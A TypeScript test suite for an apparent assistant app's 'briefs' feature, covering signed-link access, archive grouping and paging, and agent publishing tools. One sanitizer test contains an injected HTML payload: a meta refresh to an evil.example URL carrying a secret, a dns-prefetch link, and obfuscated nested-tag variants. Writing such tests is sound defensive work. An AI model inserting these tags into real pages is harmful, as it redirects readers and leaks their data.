import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { IncomingMessage, ServerResponse } from "node:http";
import { openDb } from "../src/db.js";
import { Pages } from "../src/pages.js";
import { Agent } from "../src/agent/agent.js";
import { TOOLS, toolByName } from "../src/tools/index.js";
import { ARCHIVE_PAGE_DAYS, BRIEF_CSP, briefsRoute, dayLabel, getBrief, groupByDay, listBriefs, saveBrief, stripActiveTags, stripDatePrefix } from "../src/briefs.js";
import { UI_CSS } from "../src/ui/index.js";
import { briefThemeCss } from "../src/ui/brief-themes.js";
import { zonedToUtc } from "../src/time.js";
import type { Config } from "../src/config.js";
import type { ToolCtx } from "../src/tools/types.js";

const TZ = "America/New_York";

function setup() {
  process.env.ANTHROPIC_API_KEY ??= "test-key";
  const home = mkdtempSync(join(tmpdir(), "mormo-briefs-"));
  const db = openDb(home);
  const cfg = {
    home, model: "claude-sonnet-5-5", advisor_model: "", timezone: TZ, effort: "medium", speed: "standard",
    session: { idle_hours: 6, max_messages: 400, rollover_tokens: 150_000 }, pages: { base_url: "https://mormo.example" },
  } as unknown as Config;
  // The real signer, so the key checks are the ones the server runs.
  const pages = new Pages(cfg, () => ({}), undefined, new Map());
  const ctx = { cfg, db, pages, mail: new Map(), calendars: new Map(), sendToOwner: async () => {}, now: () => Date.now() } as unknown as ToolCtx;
  const route = briefsRoute(db, pages, TZ);
  const get = async (url: string) => {
    const res = { status: 0, body: "", headers: {} as Record<string, string>, writeHead(s: number, h: Record<string, string>) { this.status = s; this.headers = h; return this; }, end(b: string) { this.body = b; return this; } };
    await route({} as IncomingMessage, res as unknown as ServerResponse, new URL(url, "https://mormo.example"), { "Content-Security-Policy": "default" });
    return res;
  };
  return { db, cfg, pages, ctx, get };
}

const DOC = (body: string) => `<!DOCTYPE html><html><head><meta charset="utf-8"><title>b</title><style>body{background:#f7f3ec}</style></head><body class="x">${body}</body></html>`;
const at = (d: number, h: number) => zonedToUtc(2026, 11, d, h, 0, TZ);

test("briefs: stored with kind, title and time, kept as written minus meta/link tags", () => {
  const { db } = setup();
  const id = saveBrief(db, { kind: "morning", title: "  Friday,\n dentist 3pm ", html: DOC("<h1>Hi</h1>") }, at(13, 7));
  const b = getBrief(db, id)!;
  assert.deepEqual({ ...b }, { id, kind: "morning", title: "Friday, dentist 3pm", created_at: at(13, 7), html: DOC("<h1>Hi</h1>") });
  assert.throws(() => db.prepare("INSERT INTO briefs(kind, title, created_at, html) VALUES('noon', 't', 1, 'x')").run(), /CHECK/);

  // Tags that act on open without a load CSP sees: gone, including split or nested tricks.
  const evil = `<meta http-equiv="refresh" content="0;url=https://evil.example/?d=secret"><LINK rel=dns-prefetch href=//x.evil.example><<link>meta http-equiv=refresh content=0><meta/HTTP-EQUIV=refresh content="0;url=x"><meta name="viewport" content="width=device-width"><p>ok</p>`;
  const clean = stripActiveTags(evil);
  assert.ok(!/http-equiv|<link/i.test(clean), clean);
  assert.ok(clean.endsWith(`<meta name="viewport" content="width=device-width"><p>ok</p>`), "viewport and content stay");
});

test("briefs: each link opens only its own brief, with its key; the archive needs its own", async () => {
  const { db, pages, get } = setup();
  const a = saveBrief(db, { kind: "morning", title: "A", html: DOC("<p>brief A</p>") }, at(12, 7));
  const b = saveBrief(db, { kind: "evening", title: "B", html: DOC("<p>brief B</p>") }, at(12, 19));
  const linkA = pages.signedLink(`/briefs/${a}`);
  const kA = new URL(linkA).searchParams.get("k")!;
  const kArchive = new URL(pages.signedLink("/briefs")).searchParams.get("k")!;

  const ok = await get(linkA);
  assert.equal(ok.status, 200);
  assert.ok(ok.body.includes("brief A"));
  // Plus what the Export PDF button needs, which test/pdf-export.test.ts checks.
  assert.ok(ok.headers["Content-Security-Policy"]!.startsWith(`${BRIEF_CSP}; script-src 'nonce-`));
  assert.match(BRIEF_CSP, /default-src 'none'/);
  assert.ok(!/script-src|https?:/.test(BRIEF_CSP), "no scripts, no external hosts");
  // In the shared shell: the back link is the first line, before the brief, and carries the
  // archive's key, not this brief's. The brief's own styles are gone.
  const afterWrap = ok.body.slice(ok.body.indexOf('<div class="wrap">') + '<div class="wrap">'.length).replace(/^<p id="pdf-export".*?<\/p>/, "");
  assert.ok(afterWrap.startsWith(`<p class="meta"><a href="${pages.signedLink("/briefs")}">← all briefs</a>`), afterWrap.slice(0, 200));
  assert.ok(afterWrap.indexOf("← all briefs") < afterWrap.indexOf("brief A"));
  // Until the owner picks a theme: the shared stylesheet and the plain layout for stats, no colors or type.
  assert.ok(ok.body.includes(`<style>${UI_CSS}${briefThemeCss("plain")}</style>`));
  assert.ok(!ok.body.includes("#f7f3ec") && !ok.body.includes('class="x"'), "the brief's own CSS and body tag are dropped");
  assert.equal(ok.body.match(/<h1>/g)?.length, 1, "the title once");

  assert.equal((await get(`/briefs/${b}?k=${kA}`)).status, 404, "A's key doesn't open B");
  assert.equal((await get(`/briefs/${a}`)).status, 404, "no key");
  assert.equal((await get(`/briefs/${a}?k=${kA.slice(0, -1)}x`)).status, 404, "wrong key");
  assert.equal((await get(`/briefs/999?k=${new URL(pages.signedLink("/briefs/999")).searchParams.get("k")}`)).status, 404, "signed but missing");
  assert.equal((await get(`/briefs?k=${kA}`)).status, 404, "a brief's key doesn't open the archive");
  assert.equal((await get(`/briefs/${a}?k=${kArchive}`)).status, 404, "the archive's key doesn't open a brief");
  assert.equal((await get(`/briefs?k=${kArchive}`)).status, 200);
  assert.equal((await get(`/briefsx?k=${kArchive}`)).status, 404);
});

test("briefs archive: a leading date is dropped from displayed titles, in the formats the model writes", () => {
  const cases: [string, string][] = [
    ["Friday, Nov 27: Dentist at 3, rain later", "Dentist at 3, rain later"],
    ["Thursday, Nov 26 evening: Quiet inbox", "Quiet inbox"],
    ["Sat Nov 28 — Flights hold, one bill due", "Flights hold, one bill due"],
    ["Sat Nov 28 – Short dash", "Short dash"],
    ["Friday, November 27, 2026: Full date", "Full date"],
    ["Nov 27 morning brief: Brief word too", "Brief word too"],
    ["Fri 11/27 - Numeric", "Numeric"],
    ["2026-11-27: ISO", "ISO"],
    ["27 Nov | Day first", "Day first"],
  ];
  for (const [title, shown] of cases) assert.equal(stripDatePrefix(title), shown, title);
  // Not a date prefix: left alone.
  for (const title of ["Friday evening", "Friday: dentist", "Nov 27", "Friday, Nov 27:", "Rain Friday, Nov 27: bring a coat", "3-2 win for the Mets", "May the 4th: picnic"])
    assert.equal(stripDatePrefix(title), title, title);
});

test("briefs archive: briefs group into one entry per local day, newest day first, oldest first within it", () => {
  const rows = [
    { id: 5, kind: "evening", title: "e2", created_at: at(27, 22) },
    { id: 4, kind: "evening", title: "e1", created_at: at(27, 19) },
    { id: 3, kind: "morning", title: "m", created_at: at(27, 7) },
    // 23:30 local on the 26th is already the 27th in UTC: grouped by local date.
    { id: 2, kind: "other", title: "late", created_at: zonedToUtc(2026, 11, 26, 23, 30, TZ) },
    { id: 1, kind: "morning", title: "oct", created_at: zonedToUtc(2026, 10, 31, 7, 0, TZ) },
  ] as const;
  const days = groupByDay([...rows], TZ);
  assert.deepEqual(days.map((d) => [d.date, d.label, d.month, d.briefs.map((b) => `${b.title}@${b.time}`)]), [
    ["2026-11-27", "2026-11-27 fri", "november 2026", ["m@2026-11-27 12:00 UTC (07:00 New York, local)", "e1@2026-11-28 00:00 UTC (19:00[-1] New York, local)", "e2@2026-11-28 03:00 UTC (22:00[-1] New York, local)"]],
    ["2026-11-26", "2026-11-26 thu", "november 2026", ["late@2026-11-27 04:30 UTC (23:30[-1] New York, local)"]],
    ["2026-10-31", "2026-10-31 sat", "october 2026", ["oct@2026-10-31 11:00 UTC (07:00 New York, local)"]],
  ]);
  assert.deepEqual(groupByDay([], TZ), []);
});

test("briefs archive: day labels are YYYY-MM-DD then the short weekday, in the owner's timezone", () => {
  assert.equal(dayLabel(zonedToUtc(2026, 11, 28, 7, 0, TZ), TZ), "2026-11-28 sat");
  // Single-digit months and days are zero-padded.
  assert.equal(dayLabel(zonedToUtc(2027, 1, 3, 12, 0, TZ), TZ), "2027-01-03 sun");
  // 23:30 New York time is the next day in UTC; the label follows the local date.
  assert.equal(dayLabel(zonedToUtc(2026, 12, 31, 23, 30, TZ), TZ), "2026-12-31 thu");
  assert.equal(dayLabel(Date.UTC(2026, 11, 1, 3, 0), TZ), "2026-11-30 mon");
});

test("briefs archive: a table row per day by month, morning and evening columns, dashes for missed runs, paged by day, kind filter", async () => {
  const { db, pages, get } = setup();
  const oct = (d: number, h: number) => zonedToUtc(2026, 10, d, h, 0, TZ);
  // November: a morning and an evening every day, one 'other', and a second evening on the 30th.
  for (let d = 1; d <= 30; d++) {
    saveBrief(db, { kind: "morning", title: `Morning ${d}`, html: DOC("m") }, at(d, 7));
    saveBrief(db, { kind: "evening", title: `Evening ${d} <b>&</b>`, html: DOC("e") }, at(d, 19));
  }
  saveBrief(db, { kind: "other", title: "Trip digest", html: DOC("o") }, at(15, 12));
  saveBrief(db, { kind: "evening", title: "Monday, Nov 30 evening: Late one", html: DOC("e") }, at(30, 22));
  // October: mornings only, on 15 days; 45 days in all, so two pages.
  for (let d = 17; d <= 31; d++) saveBrief(db, { kind: "morning", title: `Oct ${d} morning`, html: DOC("m") }, oct(d, 7));
  const k = new URL(pages.signedLink("/briefs")).searchParams.get("k")!;
  const titles = (html: string) => [...html.matchAll(/<a href="[^"]*\/briefs\/\d+[^"]*">([^<]*)<\/a>/g)].map((m) => m[1]);
  const dayRows = (html: string) => [...html.matchAll(/<tr><td>(<time .*?)<\/tr>/g)].map((m) => m[1]!);

  const p1 = (await get(`/briefs?k=${k}`)).body;
  assert.match(p1, /id="count">77 briefs</);
  assert.ok(!p1.includes("newest first") && !/Monday, November 30/.test(p1), "no day headers");
  const rows1 = dayRows(p1);
  assert.equal(rows1.length, ARCHIVE_PAGE_DAYS);
  assert.ok(rows1[0]!.startsWith('<time datetime="2026-11-30" style="white-space:nowrap">2026-11-30 mon</time></td>'), rows1[0]);
  // Morning column, then evening; two evenings that day, so each shows its time; the morning doesn't.
  assert.deepEqual(titles(rows1[0]!), ["Morning 30", "Evening 30 &#60;b&#62;&#38;&#60;/b&#62;", "Late one"]);
  assert.match(rows1[0]!, /^<time[^>]*>[^<]*<\/time><\/td><td><a [^>]*>Morning 30<\/a><\/td><td><code>2026-12-01 00:00 UTC \(19:00\[-1\] New York, local\)<\/code> <a [^>]*>Evening 30 [^<]*<\/a><br><code>2026-12-01 03:00 UTC \(22:00\[-1\] New York, local\)<\/code> <a [^>]*>Late one<\/a><\/td><td><\/td>$/);
  assert.ok(!p1.includes("<b>&</b>"));
  // The title is shown in full, wrapping, with no tooltip; the stored title is untouched.
  assert.ok(!p1.includes("…") && !/ title="/.test(rows1.join("")));
  assert.equal(listBriefs(db, { max: 1 })[0]!.title, "Monday, Nov 30 evening: Late one");
  // No time and no kind label on ordinary days.
  assert.ok(!/<code>|Morning<|MORNING/.test(rows1[1]!), rows1[1]);
  // The column names once, as the table's header; November has an 'other', so it gets that column.
  assert.match(p1, /<h2>november 2026<\/h2><div class="tw"><table><thead><tr><th>date<\/th><th>morning<\/th><th>evening<\/th><th>other<\/th><\/tr><\/thead>/);
  const nov15 = rows1.find((r) => r.includes("2026-11-15 sun"))!;
  assert.match(nov15, /<td><a [^>]*>Trip digest<\/a><\/td>$/);
  // October days have no evening: a muted dash holds the cell. No 'other' that month, so no column.
  assert.match(p1, /<h2>october 2026<\/h2><div class="tw"><table><thead><tr><th>date<\/th><th>morning<\/th><th>evening<\/th><\/tr><\/thead>/);
  const oct31 = rows1.find((r) => r.includes("2026-10-31 sat"))!;
  assert.match(oct31, /<td><a [^>]*>Oct 31 morning<\/a><\/td><td><span class="meta">—<\/span><\/td>$/);
  assert.equal(p1.split("november 2026</h2>").length, 2);
  assert.ok(p1.includes(`href="?k=${k}&#38;page=2" rel="next">older →`) && !p1.includes('rel="prev"'));
  assert.ok(p1.includes("page 1 of 2"));

  const p2 = (await get(`/briefs?k=${k}&page=2`)).body;
  const rows2 = dayRows(p2);
  assert.equal(rows2.length, 45 - ARCHIVE_PAGE_DAYS);
  assert.ok(rows2.at(-1)!.includes("2026-10-17 sat"), "oldest last");
  assert.ok(p2.includes('rel="prev"') && !p2.includes('rel="next"'));
  assert.equal(new Set([...rows1, ...rows2].map((r) => r.slice(0, 40))).size, 45, "no day on both pages");
  assert.ok((await get(`/briefs?k=${k}&page=99`)).body.includes("page 2 of 2"), "past the end shows the last page");

  // A kind filter: just that kind, no dashes, no columns header, no tags; same URLs as before.
  const ev = (await get(`/briefs?k=${k}&kind=evening`)).body;
  assert.match(ev, /id="count">31 briefs</);
  assert.ok(titles(ev).every((t) => t!.startsWith("Evening") || t === "Late one"));
  assert.ok(!/—|<th>morning/.test(ev));
  assert.match(ev, /<thead><tr><th>date<\/th><th>evening<\/th><\/tr><\/thead>/);
  assert.equal(dayRows(ev).length, 30);
  assert.ok(!ev.includes('rel="next"'), "30 days fit on one page");
  assert.ok(ev.includes(`<p>kind: <a href="?k=${k}">all</a> · <a href="?k=${k}&#38;kind=morning">morning</a> · <b aria-current="page">evening</b> · <a href="?k=${k}&#38;kind=other">other</a></p>`));
  assert.deepEqual(titles((await get(`/briefs?k=${k}&kind=other`)).body), ["Trip digest"]);
  const mo = (await get(`/briefs?k=${k}&kind=morning`)).body;
  assert.ok(mo.includes(`href="?k=${k}&#38;kind=morning&#38;page=2" rel="next"`), "paging keeps the filter");
  assert.ok((await get(`/briefs?k=${k}&kind=lunch`)).body.includes(">77 briefs<"), "an unknown kind is no filter");
  assert.ok((await get(`/briefs?k=${k}&kind=other&page=1`)).body.includes(">1 brief<"));
  const fresh = setup();
  assert.match((await fresh.get(fresh.pages.signedLink("/briefs"))).body, /<p class="meta">No briefs yet\.<\/p>/, "the shared empty state");
});

test("briefs archive: on the design system, with no CSS of its own", async () => {
  const { db, pages, get } = setup();
  saveBrief(db, { kind: "morning", title: "M", html: DOC("m") }, at(27, 7));
  const body = (await get(pages.signedLink("/briefs"))).body;
  assert.ok(body.includes(`<style>${UI_CSS}${briefThemeCss("plain")}</style>`), "the shared stylesheet and the plain theme's layout, nothing else");
  assert.match(body, /<div class="wrap"><p class="meta"><a href="\/">mormo<\/a> · briefs<\/p>\n<h1>Briefs<\/h1>/, "the shared page shell");
});

test("brief_publish from a standing-task run: no approval, a working private link, and brief_list finds it", async () => {
  const { db, ctx, get } = setup();
  const agent = new Agent(ctx, "test system", TOOLS);
  const results: string[] = [];
  const script = [
    { stop_reason: "tool_use", content: [{ type: "tool_use", id: "t1", name: "brief_publish", input: { kind: "evening", title: "Friday evening", html: DOC("<h1>Tonight</h1>") } }] },
    { stop_reason: "end_turn", content: [{ type: "text", text: "Here's tonight's brief." }] },
  ];
  (agent as unknown as { client: unknown }).client = {
    beta: {
      messages: {
        create: async (p: { messages: { content: unknown }[] }) => {
          results.push(JSON.stringify(p.messages.at(-1)!.content));
          const next = script.shift() ?? { stop_reason: "end_turn", content: [{ type: "text", text: "Done." }] };
          return { ...next, model: "test-model", usage: { input_tokens: 1, output_tokens: 1 } };
        },
      },
    },
  };
  const r = await agent.isolatedTurn("Write the evening brief and publish it.");
  assert.equal(r.notices.length, 0, "no approval asked");
  assert.equal(agent.actions.pending(Date.now()).length, 0);
  const url = /"url\\":\\"(https:[^"\\]+)/.exec(results[1]!)?.[1];
  assert.ok(url && url.startsWith("https://mormo.example/briefs/1?k="), results[1]);
  const page = await get(url);
  assert.equal(page.status, 200);
  assert.ok(page.body.includes("<h1>Tonight</h1>"));

  const listed = (await toolByName.get("brief_list")!.run({ days: 14, max: 30 }, ctx)) as { archive: string; total: number; untrusted_content: string };
  assert.equal(listed.total, 1);
  assert.ok(listed.untrusted_content.startsWith('<untrusted source="brief_list">'));
  const rows = JSON.parse(listed.untrusted_content.split("\n").slice(1, -1).join("\n")) as { id: number; kind: string; title: string; created_at: string; url: string }[];
  assert.deepEqual(rows.map((x) => [x.id, x.kind, x.title, x.url]), [[1, "evening", "Friday evening", url]]);
  assert.match(rows[0]!.created_at, /^\d{4}-\d\d-\d\d \d\d:\d\d UTC \(\d\d:\d\d(\[[-+]1\])? [A-Za-z ]+, local\)$/);
  assert.ok((await get(listed.archive)).body.includes("Friday evening"));
  assert.equal(toolByName.get("brief_list")!.readsPrivateData, true);
  assert.ok(!toolByName.get("brief_publish")!.confirm && !toolByName.get("brief_publish")!.ownerOnly);
});

test("brief_list: days and kind narrow it, newest first", async () => {
  const { db, ctx } = setup();
  const now = Date.now();
  saveBrief(db, { kind: "morning", title: "old", html: "x" }, now - 20 * 86400_000);
  saveBrief(db, { kind: "morning", title: "tue", html: "x" }, now - 3 * 86400_000);
  saveBrief(db, { kind: "evening", title: "tue eve", html: "x" }, now - 3 * 86400_000 + 3600_000);
  const run = (i: object) => toolByName.get("brief_list")!.run(toolByName.get("brief_list")!.input.parse(i), ctx) as Promise<{ total: number; untrusted_content: string }>;
  const titles = async (i: object) => (JSON.parse((await run(i)).untrusted_content.split("\n").slice(1, -1).join("\n")) as { title: string }[]).map((x) => x.title);
  assert.deepEqual(await titles({}), ["tue eve", "tue"]);
  assert.deepEqual(await titles({ kind: "morning" }), ["tue"]);
  assert.deepEqual(await titles({ days: 30, kind: "morning" }), ["tue", "old"]);
  assert.deepEqual(await titles({ days: 30, max: 1 }), ["tue eve"]);
  assert.equal((await run({ days: 30, max: 1 })).total, 3);
  assert.equal(listBriefs(db).length, 3, "kept: nothing prunes briefs");
});
